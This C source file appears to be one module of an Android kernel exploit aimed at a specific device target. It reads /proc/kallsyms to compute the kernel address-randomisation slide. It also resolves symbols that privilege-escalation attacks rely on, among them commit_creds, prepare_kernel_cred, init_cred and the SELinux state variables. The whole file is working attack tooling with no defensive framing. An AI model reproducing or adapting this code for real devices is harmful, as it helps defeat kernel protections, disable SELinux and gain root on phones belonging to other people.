#define _GNU_SOURCE
#include "kres.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#include "target_hma_al00.h"

#define KSYM_PATH "/proc/kallsyms"
#define MAX_SYM   64

static uint64_t g_text;
static uint64_t g_slide;
static int g_ok;

static const char *g_want[MAX_SYM];
static uint64_t g_addr[MAX_SYM];
static int g_nwant;

/* Parse one kallsyms line: "<addr> <type> <name>". */
static uint64_t parse_addr(const char *s, const char *end)
{
    uint64_t a = 0;
    for (const char *q = s; q < end; q++) {
        if (*q >= '0' && *q <= '9')      a = a * 16 + (uint64_t)(*q - '0');
        else if (*q >= 'a' && *q <= 'f')  a = a * 16 + (uint64_t)(*q - 'a' + 10);
        else if (*q >= 'A' && *q <= 'F')  a = a * 16 + (uint64_t)(*q - 'A' + 10);
        else return 0;                   /* not hex: give up */
    }
    return a;
}

static void consider(const char *line)
{
    const char *sp = strchr(line, ' ');
    if (!sp)
        return;
    const char *p = sp + 1;
    while (*p == ' ')
        p++;
    if (!*p)
        return;
    p++;                     /* skip the type letter */
    while (*p == ' ')
        p++;
    if (!*p)
        return;

    uint64_t a = parse_addr(line, sp);
    if (!a)
        return;

    if (!g_text && strcmp(p, "_text") == 0) {
        g_text = a;
        return;
    }
    for (int i = 0; i < g_nwant; i++) {
        if (g_want[i] && g_addr[i] == 0 && strcmp(p, g_want[i]) == 0) {
            g_addr[i] = a;
            return;
        }
    }
}

int kres_init(void)
{
    g_nwant = 0;
    g_want[g_nwant++] = "_text";
    g_want[g_nwant++] = "init_cred";
    g_want[g_nwant++] = "init_task";
    g_want[g_nwant++] = "init_user_ns";
    g_want[g_nwant++] = "commit_creds";
    g_want[g_nwant++] = "prepare_kernel_cred";
    g_want[g_nwant++] = "policydb";
    g_want[g_nwant++] = "selinux_enabled";
    g_want[g_nwant++] = "rt_sched_class";
    g_want[g_nwant++] = "ashmem_fops";
    g_addr[0] = 0;

    int fd = open(KSYM_PATH, O_RDONLY);
    if (fd < 0)
        return -1;

    char line[512];
    size_t len = 0;
    char c;
    ssize_t r;
    while ((r = read(fd, &c, 1)) == 1) {
        if (c == '\n') {
            line[len] = 0;
            consider(line);
            len = 0;
            continue;
        }
        if (len < sizeof line - 1)
            line[len++] = c;
    }
    close(fd);

    if (!g_text)
        return -1;
    g_slide = g_text - KIMAGE_TEXT_BASE;
    g_ok = 1;
    return 0;
}

uint64_t kres_slide(void)
{
    return g_slide;
}

uint64_t kres_sym(const char *name)
{
    if (!g_ok)
        return 0;

    int fd = open(KSYM_PATH, O_RDONLY);
    if (fd < 0)
        return 0;

    char line[512];
    size_t len = 0;
    char c;
    ssize_t r;
    uint64_t hit = 0;
    while ((r = read(fd, &c, 1)) == 1) {
        if (c != '\n') {
            if (len < sizeof line - 1)
                line[len++] = c;
            continue;
        }
        line[len] = 0;
        len = 0;

        const char *sp = strchr(line, ' ');
        if (!sp)
            continue;
        const char *p = sp + 1;
        while (*p == ' ') p++;
        if (!*p) continue;
        p++;
        while (*p == ' ') p++;
        if (strcmp(p, name) == 0) {
            uint64_t a = 0;
            for (const char *q = line; q < sp; q++) {
                if (*q >= '0' && *q <= '9')      a = a * 16 + (uint64_t)(*q - '0');
                else if (*q >= 'a' && *q <= 'f')  a = a * 16 + (uint64_t)(*q - 'a' + 10);
                else if (*q >= 'A' && *q <= 'F')  a = a * 16 + (uint64_t)(*q - 'A' + 10);
            }
            hit = a;
            break;
        }
    }
    close(fd);
    return hit;
}

uint64_t kres_at(uint64_t image_offset)
{
    return KIMAGE_TEXT_BASE + image_offset + g_slide;
}
